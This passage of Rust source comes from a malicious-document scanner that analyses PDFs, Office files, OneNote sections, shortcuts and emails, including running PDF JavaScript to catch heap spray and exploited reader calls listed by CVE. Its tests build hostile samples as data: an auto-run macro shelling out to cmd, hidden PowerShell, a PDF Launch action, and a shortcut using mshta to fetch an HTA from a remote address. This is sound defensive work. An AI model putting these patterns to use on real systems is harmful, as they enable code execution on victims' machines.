    document: Option<&document::DocumentFeatures>,
) -> Vec<(rules::Match, String)> {
    let mut found = Vec::new();
    let mut seen = BTreeSet::new();
    let mut scan = |place: String, bytes: &[u8]| {
        if bytes.is_empty() || !seen.insert(sha256_digest(bytes)) {
            return;
        }
        for matched in rules::matches(rules, bytes) {
            let evidence = format!("{place}: {}", matched.strings.join(", "));
            found.push((matched, evidence.trim_end_matches([':', ' ']).to_string()));
        }
    };
    scan("the file".to_string(), data);
    if let Some(document) = document {
        for embedded in &document.embedded {
            scan(format!("embedded file {}", embedded.name), &embedded.bytes);
        }
        for module in &document.macros {
            scan(format!("source of {}", module.name), &module.bytes);
        }
        for decoded in &document.decoded {
            scan(format!("unpacked text ({})", decoded.chain), &decoded.bytes);
        }
    }
    found
}

/// What is inside a PDF that is examined like a document of its own: the files that are
/// embedded in it, and its JavaScript. `None` if it has neither.
fn pdf_contents(features: &Features, depth: usize) -> Option<document::DocumentFeatures> {
    if features.attachments.is_empty()
        && features.scripts.is_empty()
        && features.qr_codes.is_empty()
        && features.qr_drawn.is_empty()
    {
        return None;
    }
    let mut document = ole::pdf_attachments(&features.attachments, depth);
    if !features.scripts.is_empty() {
        document.description = "JavaScript and files inside the PDF".to_string();
    }
    if features.attachments.is_empty() && features.scripts.is_empty() {
        document.description = "QR codes in the pictures of the PDF".to_string();
    }
    for (number, content) in &features.qr_drawn {
        let place = format!("page or form in object {number}");
        document.found(
            "qr_code_drawn",
            "A QR code is not a picture but is drawn with characters, with the cells of a table or with boxes, which keeps it from a search for codes in pictures",
            3,
            &format!("{place}: drawn with boxes"),
        );
        qr::note(&mut document, &place, std::slice::from_ref(content));
    }
    for (number, content) in &features.qr_codes {
        qr::note(
            &mut document,
            &format!("picture in object {number}"),
            std::slice::from_ref(content),
        );
    }
    // What the scripts can ask the file for
    let host = interp::Host {
        pdf: true,
        annotations: features
            .script_texts
            .iter()
            .filter(|(name, _)| name.starts_with("text of the annotation"))
            .map(|(_, text)| text.clone())
            .collect(),
        properties: features
            .script_texts
            .iter()
            .filter_map(|(name, text)| {
                let name = name
                    .strip_prefix("property ")?
                    .strip_suffix(" of the file")?;
                Some((name.to_string(), text.clone()))
            })
            .collect(),
    };
    run_scripts(&mut document, features, host);
    for (number, source) in &features.scripts {
        let name = format!("JavaScript in object {number}");
        script::checks(&mut document, &name, source);
        obfuscation::checks(&mut document, &name, source);
        document.text.push_str(source);
        document.text.push('\n');
        // Every character of the script is one byte or one character of the file
        let bytes = source.clone().into_bytes();
        document.macros.push(document::Macro {
            name,
            size: bytes.len() as u64,
            sha256: sha256_digest(&bytes),
            source: source.chars().take(vba::MOST_SOURCE_REPORTED).collect(),
            bytes: match document::KEEP_BYTES.load(std::sync::atomic::Ordering::Relaxed) {
                true => bytes,
                false => Vec::new(),
            },
            pcode: String::new(),
        });
    }
    for (name, text) in &features.script_texts {
        document.found(
            "pdf_script_takes_text",
            "A script of the PDF takes text from an annotation or from the properties of the file and runs it: code is kept there so that it is not found where scripts are looked for",
            5,
            &format!("{name}: {}", text.chars().take(80).collect::<String>()),
        );
        script::checks(&mut document, name, text);
        obfuscation::checks(&mut document, name, text);
        document.text.push_str(text);
        document.text.push('\n');
    }
    Some(document)
}

/// The weights of what the run of the scripts of a PDF shows.
const RUNS_TEXT: i64 = 4;
const FILLS_MEMORY: i64 = 6;
const EXPLOITED_CALL: i64 = 6;

/// The functions of the reader of PDFs that were used to take the reader over, with the
/// fault that each was used for. A script of an ordinary file has no use for them.
const EXPLOITED: &[(&str, &str)] = &[
    ("collab.collectemailinfo", "CVE-2007-5659"),
    ("collab.geticon", "CVE-2009-0927"),
    ("media.newplayer", "CVE-2009-4324"),
    ("spell.customdictionaryopen", "CVE-2009-1493"),
    ("printseps", "CVE-2010-4091"),
];

/// Runs the scripts of a PDF together in the machine for scripts, and notes what the run
/// shows that the scripts as they are written do not: the code that they put together and
/// run, that they fill memory, and the calls that they make.
fn run_scripts(document: &mut document::DocumentFeatures, features: &Features, host: interp::Host) {
    if features.scripts.is_empty() {
        return;
    }
    // One script uses the functions of another, so they are run as one
    let all: Vec<&str> = features
        .scripts
        .iter()
        .map(|(_, source)| source.as_str())
        .collect();
    let ran = interp::run_in(&all.join("\n;\n"), host);
    let code: Vec<&String> = ran
        .run_as_code
        .iter()
        .filter(|code| {
            code.trim().len() >= 16 && !all.iter().any(|source| source.contains(code.trim()))
        })
        .collect();
    if !code.is_empty() {
        for one in code.iter().take(3) {
            document.found(
                "pdf_script_runs_built_code",
                "A script of the PDF puts code together and runs it: the code is not in the script as it is written, and is reported as it was when it was run",
                RUNS_TEXT,
                &format!(
                    "the scripts when they are run: {}",
                    one.split_whitespace().collect::<Vec<_>>().join(" ").chars().take(100).collect::<String>()
                ),
            );
        }
        let built: String = code.iter().map(|code| format!("{code}\n")).collect();
        let name = "code that the scripts of the PDF put together and run".to_string();
        script::checks(document, &name, &built);
        obfuscation::checks(document, &name, &built);
        document.text.push_str(&built);
        let bytes = built.clone().into_bytes();
        document.macros.push(document::Macro {
            name,
            size: bytes.len() as u64,
            sha256: sha256_digest(&bytes),
            source: built.chars().take(vba::MOST_SOURCE_REPORTED).collect(),
            bytes: match document::KEEP_BYTES.load(std::sync::atomic::Ordering::Relaxed) {
                true => bytes,
                false => Vec::new(),
            },
            pcode: String::new(),
        });
    }
    if ran.filled {
        document.found(
            "pdf_script_fills_memory",
            "A script of the PDF makes more text than the machine that runs it has room for (millions of characters): memory is filled in this way to put code where a fault of the reader will run it (heap spray)",
            FILLS_MEMORY,
            "the scripts when they are run",
        );
    }
    let asked = ran.asked.join("\n").to_ascii_lowercase();
    let built = ran.run_as_code.join("\n").to_ascii_lowercase();
    let written = all.join("\n").to_ascii_lowercase();
    for (call, fault) in EXPLOITED {
        let place = match () {
            _ if asked.contains(&format!("{call}(")) => {
                "a call that the scripts make when they are run"
            }
            _ if built.contains(call) => "the code that the scripts put together",
            _ if written.contains(call) => "the scripts as they are written",
            _ => continue,
        };
        document.found(
            "pdf_script_exploited_call",
            "A script of the PDF calls a function of the reader that was used to take the reader over",
            EXPLOITED_CALL,
            &format!("{place}: {call} ({fault})"),
        );
    }
}

/// Saves the source of the macros and the embedded files of a document into a folder, with an
/// index of what is what. The names of the files are made here and end in `.txt` and `.bin`,
/// whatever the files are, so that nothing can be started from the folder by mistake. `None`
/// if the document has nothing to save.
fn extract(document: &document::DocumentFeatures, folder: &Path) -> Result<Option<String>, String> {
    let mut index = Vec::new();
    let mut files: Vec<(String, &[u8])> = Vec::new();
    for (number, module) in document.macros.iter().enumerate() {
        let safe: String = module
            .name
            .chars()
            .map(|character| match character.is_ascii_alphanumeric() {
                true => character,
                false => '_',
            })
            .take(60)
            .collect();
        let name = format!("macro_{:02}_{safe}.txt", number + 1);
        index.push(format!(
            "{name}\tmacro\t{} bytes\t{}",
            module.size, module.name
        ));
        files.push((name, &module.bytes));
        if !module.pcode.is_empty() {
            let name = format!("pcode_{:02}_{safe}.txt", number + 1);
            index.push(format!(
                "{name}\tcompiled form of the macro\t{} bytes\t{}",
                module.pcode.len(),
                module.name
            ));
            files.push((name, module.pcode.as_bytes()));
        }
    }
    let mut saved = BTreeSet::new();
    for embedded in &document.embedded {
        // A file that is in the document more than once is saved once
        if embedded.bytes.is_empty() || !saved.insert(embedded.sha256.as_str()) {
            continue;
        }
        let name = format!("file_{:02}_{}.bin", saved.len(), &embedded.sha256[..16]);
        index.push(format!(
            "{name}\t{}\t{} bytes\t{}",
            embedded.kind, embedded.size, embedded.name
        ));
        files.push((name, &embedded.bytes));
    }
    for (number, decoded) in document.decoded.iter().enumerate() {
        if decoded.bytes.is_empty() {
            continue;
        }
        let name = format!("unpacked_{:02}_{}.txt", number + 1, &decoded.sha256[..16]);
        index.push(format!(
            "{name}\tunpacked text\t{} bytes\t{}",
            decoded.size, decoded.chain
        ));
        files.push((name, &decoded.bytes));
    }
    if files.is_empty() {
        return Ok(None);
    }
    let failed = |error: std::io::Error| format!("cannot save the extracted files: {error}");
    fs::create_dir_all(folder).map_err(failed)?;
    for (name, bytes) in files {
        fs::write(folder.join(name), bytes).map_err(failed)?;
    }
    fs::write(folder.join("index.txt"), index.join("\n") + "\n").map_err(failed)?;
    Ok(Some(folder.display().to_string()))
}

/// Looks at a PDF.
fn pdf_features(data: &[u8]) -> Features {
    // Names, words and entropy, counted in the bytes of the file
    let counted = keywords::count(data);
    let pdfid_counts = counted.names;
    let pdfid_hidden_counts = counted.hidden_names;
    let pdfid_meta_counts = counted.words;
    let entropy = counted.entropy;

    // The objects of the file: which nothing refers to, the object streams and what they hold,
    // and the objects with a URI
    let found = objects::examine(data);
    let unreferenced_object_count = found.unreferenced.len() as i64;
    let objstm_ids = found.object_streams;
    let uri_object_ids = found.uri_objects;
    let object_uri_count = found.uris;
    let uri_objects_dump = found.uri_object_text;
    let encryption = found.encryption;
    let mut analysis_notes = found.notes;
    match &encryption {
        Some(stated) if stated.opened => analysis_notes.push(
            match stated.password.as_deref() {
                Some("") | None => "the file is encrypted and opens without a password: it was decrypted and read",
                Some(_) => "the file is encrypted and opens with a password that was given: it was decrypted and read",
            }
            .to_string(),
        ),
        Some(_) => analysis_notes
            .push("the file is encrypted: its strings and streams were searched as they are, without decrypting them".to_string()),
        None => {}
    }
    // The text of an encrypted file that was opened is that of its decrypted copy
    let plain: &[u8] = found.plain.as_deref().unwrap_or(data);

    // The text in which URLs, actions and keywords are searched: the decoded object streams and
    // the readable text of the file. The objects with a URI are in one of the two already
    let mut combined_text = String::new();
    combined_text.push_str(&found.decoded_text);
    combined_text.push('\n');
    combined_text.push_str(&keywords::readable_text(plain, 6));

    let urls = extract_urls(&combined_text);
    let domains: Vec<String> = {
        let mut d: BTreeSet<String> = BTreeSet::new();
        for u in &urls {
            if let Some(dom) = domain_from_url(u) {
                d.insert(dom);
            }
        }
        d.into_iter().collect()
    };
    let action_types = parse_action_types(&combined_text);
    let decoded_stream_keyword_hits = scan_decoded_stream_keywords(&combined_text);
    let url_risks: BTreeMap<String, Vec<String>> = urls
        .iter()
        .filter_map(|u| {
            let risks = assess_url_risks(u);
            if risks.is_empty() {
                None
            } else {
                Some((u.clone(), risks))
            }
        })
        .collect();
    let suspicious_filter_chains = parse_suspicious_filter_chains(&combined_text);
    let action_dictionary_anomalies = parse_action_dictionary_anomalies(&combined_text);
    let raw_structure = analyze_raw_pdf_structure(data);

    // A link has the name /URI twice, as the kind of its action and as the key of its
    // address: where the objects could be read the keys are counted, otherwise half the names
    let named_uris = pdfid_counts.get("/URI").copied().unwrap_or(0);
    let combined_uri_count = *[
        match object_uri_count {
            0 => (named_uris + 1) / 2,
            _ => 0,
        },
        object_uri_count,
        action_types.get("URI").copied().unwrap_or(0),
        uri_object_ids.len() as i64,
        urls.len() as i64,
    ]
    .iter()
    .max()
    .unwrap_or(&0);

    let mut features = Features {
        pdfid_counts,
        pdfid_hidden_counts,
        pdfid_meta_counts,
        entropy,
        urls,
        domains,
        action_types,
        decoded_stream_keyword_hits,
        url_risks,
        suspicious_filter_chains,
        action_dictionary_anomalies,
        raw_structure,
        exploit_signals: ExploitSignals {
            objstm_density: 0.0,
            stream_count: 0,
            findings: vec![],
        },
        uri_count: combined_uri_count,
        unreferenced_object_count,
        objstm_ids,
        uri_object_ids,
        uri_objects_dump,
        encryption,
        analysis_notes,
        click_targets: found.click_targets,
        layout: found.layout,
        attachments: found.attachments,
        qr_codes: found.qr_codes,
        qr_drawn: found.qr_drawn,
        scripts: found.scripts,
        script_texts: found.script_texts,
        properties: found.properties,
    };

    features.exploit_signals = exploit_signal_summary(&features);
    features
}

// ---- Batch & Main ----

fn discover_pdfs(directory: &Path, recursive: bool) -> Vec<PathBuf> {
    if recursive {
        let mut result: Vec<PathBuf> = WalkDir::new(directory)
            .into_iter()
            .filter_map(|e| e.ok())
            .filter(|e| {
                e.file_type().is_file()
                    && e.path()
                        .extension()
                        .map(|ext| {
                            DOCUMENT_ENDINGS
                                .iter()
                                .any(|ending| ext.eq_ignore_ascii_case(ending))
                        })
                        .unwrap_or(false)
            })
            .map(|e| e.into_path())
            .collect();
        result.sort();
        result
    } else {
        let mut result = Vec::new();
        if let Ok(entries) = fs::read_dir(directory) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.is_file()
                    && path
                        .extension()
                        .map(|ext| {
                            DOCUMENT_ENDINGS
                                .iter()
                                .any(|ending| ext.eq_ignore_ascii_case(ending))
                        })
                        .unwrap_or(false)
                {
                    result.push(path);
                }
            }
        }
        result.sort();
        result
    }
}

fn main() {
    let cli = Cli::parse();

    if cli.pdf.is_none() && cli.batch_dir.is_none() {
        eprintln!("error: provide either the path of a file or --batch-dir");
        std::process::exit(2);
    }

    if cli.pdf.is_some() && cli.batch_dir.is_some() {
        eprintln!("error: use either single-file mode or --batch-dir, not both");
        std::process::exit(2);
    }

    if cli.workers < 1 {
        eprintln!("error: --workers must be >= 1");
        std::process::exit(2);
    }

    let out_dir = PathBuf::from(&cli.output_dir);
    if let Err(e) = fs::create_dir_all(&out_dir) {
        eprintln!("error: cannot create output dir: {}", e);
        std::process::exit(2);
    }

    if let Some(path) = &cli.rules {
        match rules::load(Path::new(path)) {
            Ok(loaded) => {
                let _ = rules::LOADED.set(loaded);
            }
            Err(error) => {
                eprintln!("error: the rules were not read: {error}");
                std::process::exit(2);
            }
        }
    }
    // What is taken out of a file is kept to be saved, or for the rules to be matched against
    EXTRACT.store(cli.extract, std::sync::atomic::Ordering::Relaxed);
    document::KEEP_BYTES.store(
        cli.extract || cli.rules.is_some(),
        std::sync::atomic::Ordering::Relaxed,
    );
    let _ = crypt::GIVEN.set(cli.password.clone());
    vba::SHOW_PCODE.store(cli.pcode, std::sync::atomic::Ordering::Relaxed);

    if cli.timeout.is_some() {
        eprintln!("note: --timeout is no longer used, as the program runs no other programs");
    }

    if let Some(ref batch_dir_str) = cli.batch_dir {
        let batch_dir = PathBuf::from(batch_dir_str)
            .canonicalize()
            .unwrap_or_else(|_| PathBuf::from(batch_dir_str));
        if !batch_dir.is_dir() {
            eprintln!("error: directory not found: {}", batch_dir.display());
            std::process::exit(2);
        }

        let mut pdf_files = discover_pdfs(&batch_dir, cli.recursive);
        pdf_files.sort();
        if pdf_files.is_empty() {
            println!("No documents found in: {}", batch_dir.display());
            std::process::exit(0);
        }

        println!(
            "Batch scan started: {} file(s), workers={}",
            pdf_files.len(),
            cli.workers
        );

        let pool = rayon::ThreadPoolBuilder::new()
            .num_threads(cli.workers)
            .build()
            .expect("Failed to build thread pool");

        let out_dir_clone = out_dir.clone();

        // Only what the report of the batch needs is kept of each file. The whole report
        // of a file is on disk by then, and to keep them all takes more memory with every
        // file that is read
        let with_iocs = cli.iocs;
        let results: Vec<(PathBuf, Result<Kept, String>)> = pool.install(|| {
            pdf_files
                .par_iter()
                .map(|pdf_path| {
                    let result = analyze_file(pdf_path, &out_dir_clone).map(
                        |(report, json_report, text_report)| Kept {
                            url_count: report.url_count(),
                            ioc_lines: match with_iocs {
                                true => report.ioc_lines(),
                                false => Vec::new(),
                            },
                            triage: report.triage,
                            fingerprints: report.fingerprints,
                            json_report,
                            text_report,
                        },
                    );
                    (pdf_path.clone(), result)
                })
                .collect()
        });

        let mut severity_counts: BTreeMap<String, usize> = BTreeMap::new();
        for sev in &["high", "medium", "low", "informational", "unknown"] {
            severity_counts.insert(sev.to_string(), 0);
        }
        let mut errors: usize = 0;
        let mut batch_entries: Vec<BatchEntry> = Vec::new();

        for (i, (pdf_path, result)) in results.iter().enumerate() {
            println!(
                "[{}/{}] Completed {}",
                i + 1,
                pdf_files.len(),
                pdf_path.display()
            );
            match result {
                Ok(kept) => {
                    let severity = kept.triage.severity.clone();
                    *severity_counts.entry(severity).or_insert(0) += 1;
                    let rel_path = pdf_path
                        .strip_prefix(&batch_dir)
                        .map(|p| p.to_string_lossy().to_string())
                        .unwrap_or_else(|_| pdf_path.to_string_lossy().to_string());
                    batch_entries.push(BatchEntry {
                        path: pdf_path.to_string_lossy().to_string(),
                        relative_path: rel_path,
                        status: "ok".into(),
                        triage: Some(kept.triage.clone()),
                        url_count: Some(kept.url_count),
                        json_report: Some(kept.json_report.to_string_lossy().to_string()),
                        text_report: Some(kept.text_report.to_string_lossy().to_string()),
                        error: None,
                    });
                }
                Err(e) => {
                    errors += 1;
                    *severity_counts.entry("unknown".into()).or_insert(0) += 1;
                    let rel_path = pdf_path
                        .strip_prefix(&batch_dir)
                        .map(|p| p.to_string_lossy().to_string())
                        .unwrap_or_else(|_| pdf_path.to_string_lossy().to_string());
                    batch_entries.push(BatchEntry {
                        path: pdf_path.to_string_lossy().to_string(),
                        relative_path: rel_path,
                        status: "error".into(),
                        triage: None,
                        url_count: None,
                        json_report: None,
                        text_report: None,
                        error: Some(e.clone()),
                    });
                }
            }
        }

        batch_entries.sort_by(|a, b| a.relative_path.cmp(&b.relative_path));

        let relative = |path: &Path| {
            path.strip_prefix(&batch_dir)
                .map(|p| p.to_string_lossy().to_string())
                .unwrap_or_else(|_| path.to_string_lossy().to_string())
        };
        let mut compared: Vec<(String, Vec<similar::Fingerprint>)> = results
            .iter()
            .filter_map(|(path, result)| {
                let kept = result.as_ref().ok()?;
                Some((relative(path), kept.fingerprints.clone()))
            })
            .collect();
        compared.sort();
        let similar_files = similar::groups(&compared);

        let batch_report = BatchReport {
            generated_utc: Utc::now().to_rfc3339(),
            target_directory: batch_dir.to_string_lossy().to_string(),
            summary: BatchSummary {
                total_files: pdf_files.len(),
                errors,
                severity_counts: severity_counts.clone(),
            },
            similar_files,
            files: batch_entries,
        };

        let ts = Utc::now().format("%Y%m%d_%H%M%SZ").to_string();
        let batch_json_path = out_dir.join(format!("batch_analysis_{}.json", ts));
        let batch_txt_path = out_dir.join(format!("batch_analysis_{}.txt", ts));

        let json_str = serde_json::to_string_pretty(&batch_report).unwrap_or_default();
        let _ = fs::write(&batch_json_path, json_str);
        write_batch_text_report(&batch_txt_path, &batch_report);
        if cli.iocs {
            let mut lines = vec![IOC_HEADER.to_string()];
            for (_, result) in &results {
                if let Ok(kept) = result {
                    lines.extend(kept.ioc_lines.iter().cloned());
                }
            }
            let path = out_dir.join(format!("batch_iocs_{}.csv", ts));
            let _ = fs::write(&path, lines.join("\n") + "\n");
            println!("Batch IOC file: {}", path.display());
        }

        println!("Batch scan complete");
        println!("Batch JSON report: {}", batch_json_path.display());
        println!("Batch text report: {}", batch_txt_path.display());
        println!("Severity counts: {:?}", severity_counts);
        if !batch_report.similar_files.is_empty() {
            println!(
                "Groups of files that have something in common: {}",
                batch_report.similar_files.len()
            );
        }
        if errors > 0 {
            println!("Files with errors: {}", errors);
        }
        let worst = results
            .iter()
            .filter_map(|(_, result)| result.as_ref().ok())
            .map(|kept| severity_rank(&kept.triage.severity))
            .max()
            .unwrap_or(0);
        if cli
            .fail_on
            .as_deref()
            .is_some_and(|limit| worst >= severity_rank(limit))
        {
            std::process::exit(3);
        }
        std::process::exit(0);
    }

    // Single-file mode
    let pdf_str = cli.pdf.unwrap();
    let pdf_path = PathBuf::from(&pdf_str);
    let pdf_path = pdf_path.canonicalize().unwrap_or_else(|_| {
        eprintln!("error: file not found: {}", pdf_str);
        std::process::exit(2);
    });

    if !pdf_path.is_file() {
        eprintln!("error: file not found: {}", pdf_path.display());
        std::process::exit(2);
    }

    match analyze_file(&pdf_path, &out_dir) {
        Ok((report, json_path, txt_path)) => {
            let iocs_path = json_path.with_file_name(
                json_path
                    .file_name()
                    .map(|name| name.to_string_lossy().replace("_analysis_", "_iocs_"))
                    .unwrap_or_default()
                    .replace(".json", ".csv"),
            );
            if cli.iocs {
                let mut lines = vec![IOC_HEADER.to_string()];
                lines.extend(report.ioc_lines());
                let _ = fs::write(&iocs_path, lines.join("\n") + "\n");
            }
            let failed = cli.fail_on.as_deref().is_some_and(|limit| {
                severity_rank(&report.triage.severity) >= severity_rank(limit)
            });
            if cli.json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&report).unwrap_or_default()
                );
                std::process::exit(if failed { 3 } else { 0 });
            }
            println!("Analysis complete: {}", pdf_path.display());
            println!(
                "Severity: {} (score={})",
                report.triage.severity, report.triage.score
            );
            if let Some(folder) = &report.extracted_to {
                println!("Extracted files: {folder}");
            }
            println!("JSON report: {}", json_path.display());
            println!("Text report: {}", txt_path.display());
            if cli.iocs {
                println!("IOC file: {}", iocs_path.display());
            }
            if failed {
                std::process::exit(3);
            }
        }
        Err(e) => {
            eprintln!("Analysis failed: {}", e);
            std::process::exit(1);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn text_in_utf16_is_read_as_text() {
        let wide = |text: &str, low_first: bool| {
            let mut bytes = match low_first {
                true => vec![0xff, 0xfe],
                false => vec![0xfe, 0xff],
            };
            for unit in text.encode_utf16() {
                bytes.extend(match low_first {
                    true => unit.to_le_bytes(),
                    false => unit.to_be_bytes(),
                });
            }
            bytes
        };
        let text = "<html><body>gr\u{fc}\u{df}e</body></html>";
        assert_eq!(from_utf16(&wide(text, true)).unwrap(), text.as_bytes());
        assert_eq!(from_utf16(&wide(text, false)).unwrap(), text.as_bytes());
        assert_eq!(from_utf16(text.as_bytes()), None);
        // Bytes that start with the mark by chance and are no text
        let mut bytes = vec![0xff, 0xfe];
        bytes.extend((0..600u32).flat_map(|number| (number * 7919).to_le_bytes()));
        assert_eq!(from_utf16(&bytes), None);
        assert_eq!(from_utf16(&[0xff]), None);
    }

    #[test]
    fn a_file_is_known_by_what_the_program_that_opens_it_goes_by() {
        let kind = |name: &str, data: &[u8]| match file_kind(Path::new(name), data) {
            FileKind::Pdf => "pdf",
            FileKind::Ooxml => "ooxml",
            FileKind::Archive => "archive",
            FileKind::Html => "html",
            FileKind::Other(_) => "other",
            _ => "another",
        };
        // What starts as a ZIP file and holds no file
        assert_eq!(kind("a.zip", b"PK\x03\x04 and no more"), "archive");
        assert_eq!(kind("a.zip", b"PK\x03\x04 and then %PDF-1.4"), "pdf");
        // A page by its name
        assert_eq!(kind("a.html", b"<p>text</p><form></form>"), "html");
        assert_eq!(kind("a.txt", b"<p>text</p><form></form>"), "other");
        assert_eq!(kind("a.hta", b"\x00\x01<script>a()</script>"), "html");
        assert_eq!(kind("a.bin", b"\x00\x01<script>a()</script>"), "other");
        // An Office document in one XML file
        let flat = b"<?xml version=\"1.0\"?><pkg:package xmlns:pkg=\"http://schemas.microsoft.com/office/2006/xmlPackage\"/>";
        assert_eq!(kind("a.xml", flat), "ooxml");
        assert_eq!(kind("a.xml", b"<?xml version=\"1.0\"?><note/>"), "other");
    }

    #[test]
    fn url_risks_count_by_kind_and_not_by_address() {
        let risks = |url: &str| assess_url_risks(url);
        // One name before the registered one is no risk, and neither is a key as user
        assert!(risks("http://www.ars.usda.gov/research").is_empty());
        assert!(risks("https://docs.site.example.co.uk/a").is_empty());
        assert!(risks("https://0123456789abcdef0123456789abcdef@errors.site.example/7").is_empty());
        assert!(risks("https://site.example/authors/verified").is_empty());
        assert_eq!(
            risks("https://login.bank.example.account.other.example/a"),
            ["many_subdomains"]
        );
        assert_eq!(
            risks("https://bank.example@other.example/login"),
            ["credential_or_token_lure_terms", "userinfo_in_url"]
        );
        assert_eq!(risks("http://192.0.2.7/a"), ["ip_literal_host"]);

        // Ten addresses with a long token add what one adds
        let mut many = BTreeMap::new();
        for at in 0..10 {
            many.insert(
                format!("https://site.example/{at}"),
                vec!["long_token_in_path_or_query".to_string()],
            );
        }
        // In a file with few addresses each one counts, in a page with many they count once
        assert_eq!(url_risk_score(&many, 10).unwrap().0, 6);
        assert_eq!(url_risk_score(&many, 60).unwrap().0, 1);
        many.insert(
            "http://192.0.2.7/a".to_string(),
            vec!["ip_literal_host".to_string()],
        );
        many.insert(
            "http://site.zip/a".to_string(),
            vec!["suspicious_tld".to_string()],
        );
        let (weight, reason) = url_risk_score(&many, 60).unwrap();
        assert_eq!(weight, 5);
        assert_eq!(
            reason,
            "URL risk indicators found: ip_literal_host, long_token_in_path_or_query, suspicious_tld"
        );
        assert!(url_risk_score(&BTreeMap::new(), 0).is_none());
    }

    #[test]
    fn a_table_of_objects_in_a_stream_is_no_anomaly() {
        let with_stream = b"%PDF-1.5\n1 0 obj\n<< /Type /XRef /Root 2 0 R >>\nstream\n\nendstream\nendobj\nstartxref\n9\n%%EOF\n";
        assert_eq!(
            analyze_raw_pdf_structure(with_stream).anomalies,
            Vec::<String>::new()
        );
        let without = b"%PDF-1.5\n1 0 obj\n<< /Type /Catalog >>\nendobj\nstartxref\n9\n%%EOF\n";
        assert_eq!(
            analyze_raw_pdf_structure(without).anomalies,
            ["no_plain_xref_or_trailer_found"]
        );
    }

    /// A folder for the files of one test.
    fn folder(name: &str) -> PathBuf {
        let folder =
            std::env::temp_dir().join(format!("maldocscan_unit_{}_{}", name, std::process::id()));
        let _ = fs::remove_dir_all(&folder);
        fs::create_dir_all(&folder).unwrap();
        folder
    }

    #[test]
    fn an_older_office_file_is_known_by_its_content_and_analyzed() {
        let source = "Attribute VB_Name = \"ThisDocument\"\r\nSub Document_Open()\r\n  Shell \"cmd /c echo http://198.51.100.7/login\", 0\r\nEnd Sub\r\n";
        let project = vba::samples::project("Macros/VBA", &[("ThisDocument", source)]);
        let text = [0u8; 600];
        let mut streams: Vec<(&str, &[u8])> = vec![("WordDocument", &text)];
        streams.extend(
            project
                .iter()
                .map(|(name, bytes)| (name.as_str(), bytes.as_slice())),
        );
        let folder = folder("ole");
        // The name says nothing: the content does
        let file = folder.join("invoice.rtf");
        fs::write(&file, cfb::samples::ole(&streams)).unwrap();

        let (report, json_path, text_path) = analyze_file(&file, &folder).unwrap();
        assert_eq!(report.file_type, "ole");
        assert!(report.features.is_none());
        assert_eq!(report.triage.severity, "high");
        let document = report.document.unwrap();
        assert_eq!(document.description, "Word document (97-2003)");
        let ids: Vec<&str> = document
            .indicators
            .iter()
            .map(|indicator| indicator.id.as_str())
            .collect();
        assert_eq!(ids, ["vba_macros", "auto_run_macro", "macro_runs_program"]);
        assert_eq!(document.urls, ["http://198.51.100.7/login"]);

        let saved: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(json_path).unwrap()).unwrap();
        assert_eq!(saved["document"]["macros"][0]["name"], "ThisDocument");
        assert!(saved["document"]["macros"][0]["source"]
            .as_str()
            .unwrap()
            .contains("Sub Document_Open()"));
        let written = fs::read_to_string(text_path).unwrap();
        assert!(
            written.contains("Type: ole")
                && written.contains("Macros (1)")
                && written.contains("\nThisDocument: "),
            "{written}"
        );

        // The macros are saved when the bytes are kept
        document::KEEP_BYTES.store(true, std::sync::atomic::Ordering::Relaxed);
        EXTRACT.store(true, std::sync::atomic::Ordering::Relaxed);
        let (report, _, _) = analyze_file(&file, &folder).unwrap();
        EXTRACT.store(false, std::sync::atomic::Ordering::Relaxed);
        document::KEEP_BYTES.store(false, std::sync::atomic::Ordering::Relaxed);
        let extracted = PathBuf::from(report.extracted_to.unwrap());
        assert_eq!(
            fs::read_to_string(extracted.join("macro_01_ThisDocument.txt")).unwrap(),
            source
        );
        assert!(fs::read_to_string(extracted.join("index.txt"))
            .unwrap()
            .starts_with("macro_01_ThisDocument.txt\tmacro\t"));

        // A OneNote section with a script attached
        let section = folder.join("notes.one");
        fs::write(
            &section,
            onenote::samples::section(&[b"@echo off\r\npowershell -w hidden"], "open.bat"),
        )
        .unwrap();
        let (report, _, _) = analyze_file(&section, &folder).unwrap();
        assert_eq!(report.file_type, "onenote");
        assert_eq!(report.triage.severity, "high");
        let ids: Vec<String> = report
            .document
            .unwrap()
            .indicators
            .into_iter()
            .map(|indicator| indicator.id)
            .collect();
        assert_eq!(
            ids,
            [
                "attached_file",
                "embedded_script",
                "script_runs_program",
                "script_hides",
                "risky_attachment"
            ]
        );

        // An email with a PDF attached that starts a program
        let letter = folder.join("letter.eml");
        fs::write(
            &letter,
            "From: a@example.test\r\nTo: b@example.test\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: application/pdf\r\nContent-Disposition: attachment; filename=\"a.pdf\"\r\n\r\n%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R >>\nendobj\n2 0 obj\n<< /S /JavaScript /JS (app.alert(1)) >>\nendobj\n3 0 obj\n<< /S /Launch /F (cmd.exe) >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n\r\n--b--\r\n",
        )
        .unwrap();
        let (report, _, _) = analyze_file(&letter, &folder).unwrap();
        assert_eq!(report.file_type, "mime");
        let document = report.document.unwrap();
        assert_eq!(document.description, "Email message");
        assert_eq!(document.indicators[0].id, "risky_pdf");
        assert_eq!(document.embedded[0].name, "a.pdf");
        assert_eq!(document.embedded[0].kind, "PDF");

        // A shortcut and a page, told by their content
        let link = folder.join("invoice.pdf.lnk");
        fs::write(
            &link,
            lnk::samples::shortcut(
                "C:\\Windows\\System32\\mshta.exe",
                "http://198.51.100.7/a.hta",
                "",
                1,
            ),
        )
        .unwrap();
        let (report, _, _) = analyze_file(&link, &folder).unwrap();
        assert_eq!(report.file_type, "lnk");
        assert_eq!(report.triage.severity, "high");
        let page = folder.join("scan.doc");
        fs::write(&page, "<html><form><input type=\"password\"></form></html>").unwrap();
        let (report, _, _) = analyze_file(&page, &folder).unwrap();
        assert_eq!(report.file_type, "html");
        assert_eq!(report.document.unwrap().indicators[0].id, "credential_form");

        // A file that is named as a document and is none is refused
        let other = folder.join("notes.doc");
        fs::write(&other, "just some text").unwrap();
        let refused = analyze_file(&other, &folder).unwrap_err();
        assert!(
            refused.contains("none of the kinds of documents"),
            "{refused}"
        );
        // Named as a PDF, or with the mark of one, it is read as a PDF
        let named = folder.join("broken.pdf");
